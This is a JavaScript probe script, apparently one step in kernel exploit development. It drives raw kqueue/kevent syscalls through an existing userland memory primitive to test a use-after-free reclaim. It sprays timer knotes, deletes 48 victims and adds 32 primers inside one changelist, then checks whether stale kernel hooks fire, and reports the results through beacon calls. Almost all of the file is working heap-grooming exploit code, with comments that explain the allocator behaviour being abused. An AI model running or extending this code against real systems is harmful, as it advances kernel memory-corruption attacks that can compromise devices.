// probe549 — R1 allocator oracle: same-syscall EV_DELETE + EV_ADD reclaim.
//
// Built from subagent_free_reclaim_anomaly.md §7 R1.
//
// The 48-free + 200-bind write shapes failed because the delete (free) and the
// bind (alloc) are SEPARATE syscalls, and the process migrates across
// {9,11,13,14,15} (affinity does not stick): the free lands in CPU X's cache[0],
// the binds run on CPU Y. The freelist maths itself is fine (cache[0] cap 23,
// low water 17, 7-item dumps -> 48 same-CPU frees promote ~28 chunks).
//
// This probe removes the migration window: ONE kevent changelist does
//   [48 x EV_DELETE victim idents]  then  [32 x EV_ADD far-future primers]
// so the frees and the next 0x68 hook allocations happen inside the same
// syscall (no user/kernel boundary between them). If a primer's hook reuses a
// freed victim hook, the stale task at hook+0x48 reads the primer's legitimate
// ta_func 0x80472120 / ta_context=primer knote and activates the primer.
//
//   -12 hold: two 16 KiB bulk kqueues (~7.2 ms) so a 3.5 ms settleTs (past the
//   <=3 ms fire bound) and the delete+add still fit.
//   poll(kqV) after the hold: countRet>0 (ident 0x9000)  => same-syscall reclaim
//   works. countRet 0 => free/reclaim is broken even without migration.
//
// Alias caveat (single_kevent.md): a stale task on a NON-reclaimed hook whose
// old ta_context address was reused by a primer *knote* can also activate a
// primer. So read the countRet: ~most of 32 => broad hook reuse; a few => alias.
const SYS = {
  mmap: 477, open: 5, read: 3, write: 4, socketpair: 135, nanosleep: 240,
  kqueue: 362, kevent: 363,
};
const N12 = 0x4000;
const CHUNK = 128;
const NCHUNK = N12 / CHUNK;     // 128 rounds, 2 arms each -> 32768 nodes
const VICT = 48;                   // victims
const PRIM = 32;                  // primers
const LOW = [0x10000000, 0x20000000];
const MAP_FIXED_EXCL = 0x5012;
const F12 = 0x0001fff4;         // EV_ADD | filter -12
const F15V = 0x0019fff1;        // EV_ADD|EV_ONESHOT|EV_DISABLE | -15
const F15D = 0x0002fff1;        // EV_DELETE | -15
const F15P = 0x0011fff1;        // EV_ADD|EV_ONESHOT | -15

let headCh = 0, bulkP = 0, bulkP2 = 0, vicCh = 0, trigCh = 0, evbuf = 0;
let ff = 0, sv = 0, zv = 0, np = 0, ts = 0, ev = 0, tsPast = 0, tsFuture = 0, tsZero = 0;
let settleTs = 0, sleep20 = 0, sleep200 = 0;
let P = -1, P2 = -1, zeroFd = -1, svR = -1, svW = -1;
let kqS = -1, kqP = -1, kqP2 = -1, kqV = -1;
let zeroRet = -2, zero2 = -2, blk = -2, armVic = -2, trigRet = -2, countRet = -2, id0Val = -1, count2 = -2;

function fill12(base, countRet, ident0) {
  for (let i = 0; i < countRet; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, F12); write32(b + 0xc, 1);
    write64(b + 0x10, 0n); write64(b + 0x18, 0n);
  }
}
function fillVic() {
  for (let i = 0; i < VICT; i++) {
    const b = vicCh + i * 0x20;
    write64(b, BigInt(0x7000 + i));
    write32(b + 8, F15V); write32(b + 0xc, 0);
    write64(b + 0x10, BigInt(tsPast)); write64(b + 0x18, 0n);
  }
}
function fillTrig() {
  for (let i = 0; i < VICT; i++) {
    const b = trigCh + i * 0x20;
    write64(b, BigInt(0x7000 + i));
    write32(b + 8, F15D); write32(b + 0xc, 0);
    write64(b + 0x10, 0n); write64(b + 0x18, 0n);
  }
  for (let i = 0; i < PRIM; i++) {
    const b = trigCh + (VICT + i) * 0x20;
    write64(b, BigInt(0x9000 + i));
    write32(b + 8, F15P); write32(b + 0xc, 0);
    write64(b + 0x10, BigInt(tsFuture)); write64(b + 0x18, 0n);
  }
}
function poc_prepare() {
  headCh = malloc(0x20);
  bulkP = malloc(CHUNK * 0x20);
  bulkP2 = malloc(CHUNK * 0x20);
  vicCh = malloc(VICT * 0x20);
  trigCh = malloc((VICT + PRIM) * 0x20);
  evbuf = malloc(PRIM * 0x20);
  ff = malloc(0x1000); for (let i = 0; i < 0x1000; i++) write8(ff + i, 0xff);
  sv = malloc(8);
  ev = malloc(0x40);
  ts = malloc(16); write64(ts, 2n); write64(ts + 8, 0n);
  tsPast = malloc(16); write64(tsPast, 0xffffffffffffffffn); write64(tsPast + 8, 0n);
  tsFuture = malloc(16); write64(tsFuture, 99n); write64(tsFuture + 8, 0n);
  tsZero = malloc(16); write64(tsZero, 0n); write64(tsZero + 8, 0n);
  settleTs = malloc(16); write64(settleTs, 0n); write64(settleTs + 8, 3500000n);   // 3.5 ms
  sleep20 = malloc(16); write64(sleep20, 0n); write64(sleep20 + 8, 20000000n);
  sleep200 = malloc(16); write64(sleep200, 0n); write64(sleep200 + 8, 200000000n);
  const z = '/dev/zero'; zv = malloc(z.length + 1);
  for (let i = 0; i < z.length; i++) write8(zv + i, z.charCodeAt(i));
  write8(zv + z.length, 0);
  const n = '/dev/null'; np = malloc(n.length + 1);
  for (let i = 0; i < n.length; i++) write8(np + i, n.charCodeAt(i));
  write8(np + n.length, 0);
  fillVic(); fillTrig();
  globalThis.POC_ROUNDS = NCHUNK + 3;   // 0..130: final at 129, late poll at 130
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const R = globalThis.POC_ROUND;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  const call = (rax, args, tag) => ({ rax, address: t.syscall_wrapper, args, tag });
  if (R === 0) return [
    call(SYS.mmap, [LOW[0], 0x10000, 3, MAP_FIXED_EXCL, -1, 0], 'mapP0'),
    call(SYS.mmap, [LOW[1], 0x10000, 3, MAP_FIXED_EXCL, -1, 0], 'mapP1'),
    call(SYS.open, [np, 0, 0], 'null'),
    call(SYS.open, [zv, 0, 0], 'zero'),
    call(SYS.socketpair, [1, 1, 0, sv], 'sp'),
    call(SYS.kqueue, [], 'kqS'),
    call(SYS.kqueue, [], 'kqP'),
    call(SYS.kqueue, [], 'kqP2'),
    call(SYS.kqueue, [], 'kqV'),
    ER,
  ];
  if (R === 1) {
    if (P < 0 || P2 < 0) return [ER];
    fill12(headCh, 1, P);
    fill12(bulkP, CHUNK, P);
    fill12(bulkP2, CHUNK, P2);
    const calls = [];
    for (let i = 0; i < 4; i++) {
      calls.push(call(SYS.write, [svW, ff, 0x1000], 'fillW' + i));
      calls.push(call(SYS.read, [svR, P + 0x1000 * i, 0x1000], 'fillR' + i));
    }
    for (let i = 0; i < 4; i++) {
      calls.push(call(SYS.write, [svW, ff, 0x1000], 'fillW2_' + i));
      calls.push(call(SYS.read, [svR, P2 + 0x1000 * i, 0x1000], 'fillR2_' + i));
    }
    calls.push(call(SYS.kevent, [kqS, headCh, 1, 0, 0, 0], 'armHead'));
    calls.push(call(SYS.kevent, [kqP, bulkP, CHUNK, 0, 0, 0], 'armP0'));
    calls.push(call(SYS.kevent, [kqP2, bulkP2, CHUNK, 0, 0, 0], 'armP2_0'));
    calls.push(ER);
    return calls;
  }
  if (R >= 2 && R <= NCHUNK) {
    const c = R - 1;
    fill12(bulkP, CHUNK, P + c * CHUNK);
    fill12(bulkP2, CHUNK, P2 + c * CHUNK);
    return [
      call(SYS.kevent, [kqP, bulkP, CHUNK, 0, 0, 0], 'armP' + c),
      call(SYS.kevent, [kqP2, bulkP2, CHUNK, 0, 0, 0], 'armP2_' + c),
      ER,
    ];
  }
  if (R === NCHUNK + 1) return [
    call(SYS.read, [zeroFd, P, N12], 'zeroPage'),
    call(SYS.read, [zeroFd, P2, N12], 'zeroPage2'),
    call(SYS.kevent, [kqS, 0, 0, ev, 1, ts], 'headBlock'),
    call(SYS.kevent, [kqV, vicCh, VICT, 0, 0, 0], 'armVic'),
    call(SYS.nanosleep, [settleTs, 0], 'settleTs'),
    call(SYS.kevent, [kqV, trigCh, VICT + PRIM, 0, 0, 0], 'trigger'),
    call(SYS.nanosleep, [sleep20, 0], 'afterHold'),
    call(SYS.kevent, [kqV, 0, 0, evbuf, PRIM, tsZero], 'countRet'),
    ER,
  ];
  if (R === NCHUNK + 2) return [
    call(SYS.nanosleep, [sleep200, 0], 'sleep200'),
    call(SYS.kevent, [kqV, 0, 0, evbuf, PRIM, tsZero], 'count2'),
    ER,
  ];
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const u32 = (a) => { try { return read_uint32(read_memory(a, 4, 'r'), 0); } catch (e) { return -1; } };
  if (R === 0) {
    P = num(v[1]) === LOW[0] ? LOW[0] : -1;
    P2 = num(v[2]) === LOW[1] ? LOW[1] : -1;
    zeroFd = num(v[4]);
    svR = u32(sv); svW = u32(sv + 4);
    kqS = num(v[6]); kqP = num(v[7]); kqP2 = num(v[8]); kqV = num(v[9]);
    beacon('P549R', `P=${P}|P2=${P2}|zero=${zeroFd}|sp=${svR},${svW}|kq=${kqS},${kqP},${kqP2},${kqV}`);
    return false;
  }
  if (R === 1) { beacon('P549F', `arm0=${num(v[v.length - 4])},${num(v[v.length - 3])},${num(v[v.length - 2])}`); return false; }
  if (R >= 2 && R <= NCHUNK - 1) return false;
  if (R === NCHUNK) { beacon('P549B', `armLast=${num(v[2])}|chunks=${NCHUNK}`); return false; }
  if (R === NCHUNK + 2) {
    count2 = num(v[2]);
    let ids2 = '';
    try { for (let k = 0; k < Math.min(count2 > 0 ? count2 : 0, 8); k++) ids2 += (k ? ',' : '') + '0x' + u32(evbuf + k * 0x20).toString(16); } catch (e) {}
    beacon('P549P2', `count2=${count2}|ids2=${ids2}`);
    return false;
  }
  zeroRet = num(v[1]); zero2 = num(v[2]); blk = num(v[3]); armVic = num(v[4]);
  trigRet = num(v[6]); countRet = num(v[8]); id0Val = u32(evbuf);
  let ids = '';
  try {
    const lim = Math.min(countRet > 0 ? countRet : 0, 8);
    for (let k = 0; k < lim; k++) ids += (k ? ',' : '') + '0x' + u32(evbuf + k * 0x20).toString(16);
  } catch (e) {}
  beacon('P549A', `zero=${zeroRet},${zero2}|blk=${blk}|vic=${armVic}|trigRet=${trigRet}|countRet=${countRet}|ids=${ids}`);
  return false;
}
function poc_finish() {}
